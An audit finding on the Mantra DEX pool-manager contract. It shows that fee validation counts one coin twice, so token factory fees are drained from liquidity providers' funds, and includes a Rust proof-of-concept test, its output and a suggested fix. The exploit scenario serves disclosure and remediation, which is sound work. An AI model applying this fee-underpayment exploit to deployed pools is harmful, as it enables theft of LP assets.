# `validate_fees_are_paid()` counts the pool fee coin as the token factory fee, so LP funds pay it

Risk: Medium   Links to affected code:
- https://github.com/code-423n4/2024-11-mantra-dex/blob/26714ea59dab7ecfafca9db1138d60adcf513588/contracts/pool-manager/src/helpers.rs#L559-L597
- https://github.com/code-423n4/2024-11-mantra-dex/blob/26714ea59dab7ecfafca9db1138d60adcf513588/contracts/pool-manager/src/manager/commands.rs#L105-L109
- https://github.com/code-423n4/2024-11-mantra-dex/blob/26714ea59dab7ecfafca9db1138d60adcf513588/contracts/pool-manager/src/manager/commands.rs#L204-L207

## Finding description and impact

When the chain's token factory charges a denom creation fee in several coins and one of them is the pool creation fee denom, `validate_fees_are_paid()` takes the branch at `helpers.rs:559`. It checks the pool-fee coin only against the pool creation fee, then accepts the token factory fee if **any** listed coin was sent in full. The coin that just paid the pool creation fee satisfies that check, so one payment is counted twice:

```rust
            let paid_pool_fee_amount = get_paid_pool_fee_amount(info, pool_fee_denom)?;
            ensure!(
                paid_pool_fee_amount == pool_creation_fee.amount,   // <- only the pool fee is required in this denom
            ...
            // Check if the user paid the token factory fee in any other of the allowed denoms
            let tf_fee_paid = denom_creation_fee.iter().any(|fee| {   // <- the pool-fee coin itself passes here
            ...
                paid_fee_amount == fee.amount
```

The pool creation fee is sent to the fee collector (`commands.rs:116-124`), and the LP denom is created with the pool manager as sender (`commands.rs:204-207`), so the token factory draws its fee from the pool manager's balance, which holds every pool's liquidity. The contract's own other branch (`helpers.rs:616`) uses `.all(...)` over the same list, i.e. it expects every listed coin to be charged.

**Impact.** With a token factory fee of 1,000 uom + 1,000 uusd and a pool creation fee of 1,000 uusd, an attacker creates 5 pools sending only 1,000 uusd each. The test asserts that the pool manager's balance falls from 1,000,000 to 995,000 in both uom and uusd (1,000,000 − 5 × 1,000), while the pool ledger still records 1,000,000 / 1,000,000 for the honest pool. The honest LP's full withdrawal then fails: liquidity providers pay 1,000 uom + 1,000 uusd per pool anyone creates, and the last LP to withdraw cannot. Precondition: the chain's token factory fee lists more than one coin, one being the pool creation fee denom (a chain parameter, not set by the attacker); the code has a dedicated branch for this case.

Severity: LP assets leave the contract, but only under that chain fee setting, an external requirement; this matches Code4rena's Medium wording (assets at risk with stated assumptions and external requirements). The contest README asks this exact question: "Is it possible to extract value while creating pools by not paying the right fees, i.e. pool creation fee + token factory fee?"

## Proof of Concept

Put `hunt_a.rs` in `contracts/pool-manager/src/tests/`, add `pub mod hunt_a;` to `src/tests/mod.rs`, and add `osmosis-std.workspace = true` under `[dev-dependencies]` in `contracts/pool-manager/Cargo.toml`. The test replaces the token factory with `MultiFeeTf`, a minimal model that draws the whole `denom_creation_fee` list from the `MsgCreateDenom` sender (the test file cites osmosis-std 0.26.0, `tokenfactory/v1beta1.rs:36-38`, for this behaviour; the model burns the coins instead of moving them to the community pool) and delegates mint/burn to the repo's `StargateMock`.

```rust
    // honest creator pays the full fee (pool fee + tf fee) and an LP deposits
    create(&mut app, &users[1], "honest", vec![coin(1_000, "uom"), coin(1_000, "uusd")]).unwrap();
    app.execute_contract(users[1].clone(), pm.clone(), &ExecuteMsg::ProvideLiquidity { /* o.honest */ ..},
        &[coin(1_000_000, "uom"), coin(1_000_000, "uusd")]).unwrap();
    assert_eq!(bal(&app, "uom"), 1_000_000);
    assert_eq!(bal(&app, "uusd"), 1_000_000);

    // token factory params now charge 1_000 uom + 1_000 uusd per denom
    *fees.lock().unwrap() = vec![coin(1_000, "uom"), coin(1_000, "uusd")];
    let attacker = users[2].clone();
    for i in 0..5 {
        create(&mut app, &attacker, &format!("atk{i}"), vec![coin(1_000, "uusd")]).unwrap();
    }
    assert_eq!(bal(&app, "uom"), 1_000_000 - 5 * 1_000);
    assert_eq!(bal(&app, "uusd"), 1_000_000 - 5 * 1_000);

    let lp = format!("factory/{}/o.honest.LP", pm);
    let lp_bal = app.wrap().query_balance(&users[1], &lp).unwrap().amount;
    let r = app.execute_contract(users[1].clone(), pm.clone(),
        &ExecuteMsg::WithdrawLiquidity { pool_identifier: "o.honest".to_string() },
        &[coin(lp_bal.u128(), lp)]);
    assert!(r.is_err(), "withdraw should fail: contract is insolvent");
```

Run (workspace root): `cargo test  hunt_ -- --test-threads=1` (only this test: `cargo test -p pool-manager hunt_a10`)

Output (our replay):
```
test tests::hunt_a::hunt_a10_pool_creation_tf_fee_paid_from_lp_funds ... ok
test result: ok. 22 passed; 0 failed; 0 ignored; 0 measured; 49 filtered out; finished in 1.26s
```

1. Token factory fee is 1,000 uom; the honest creator pays 1,000 uom + 1,000 uusd and deposits 1,000,000 of each.
2. The token factory fee becomes 1,000 uom + 1,000 uusd.
3. The attacker creates 5 pools paying 1,000 uusd each; each creation draws 1,000 uom + 1,000 uusd from the pool manager.
4. The honest LP's full withdrawal reverts.

## Recommended mitigation steps

Require the token factory fee on top of the pool fee in the shared denom, and every other listed coin, as the other branch does (untested):

```diff
-            ensure!(
-                paid_pool_fee_amount == pool_creation_fee.amount,
+            let expected = pool_creation_fee.amount.checked_add(tf_fee.amount)?;
+            ensure!(
+                paid_pool_fee_amount == expected,
 ...
-            let tf_fee_paid = denom_creation_fee.iter().any(|fee| {
+            let tf_fee_paid = denom_creation_fee.iter().filter(|fee| &fee.denom != pool_fee_denom).all(|fee| {
```
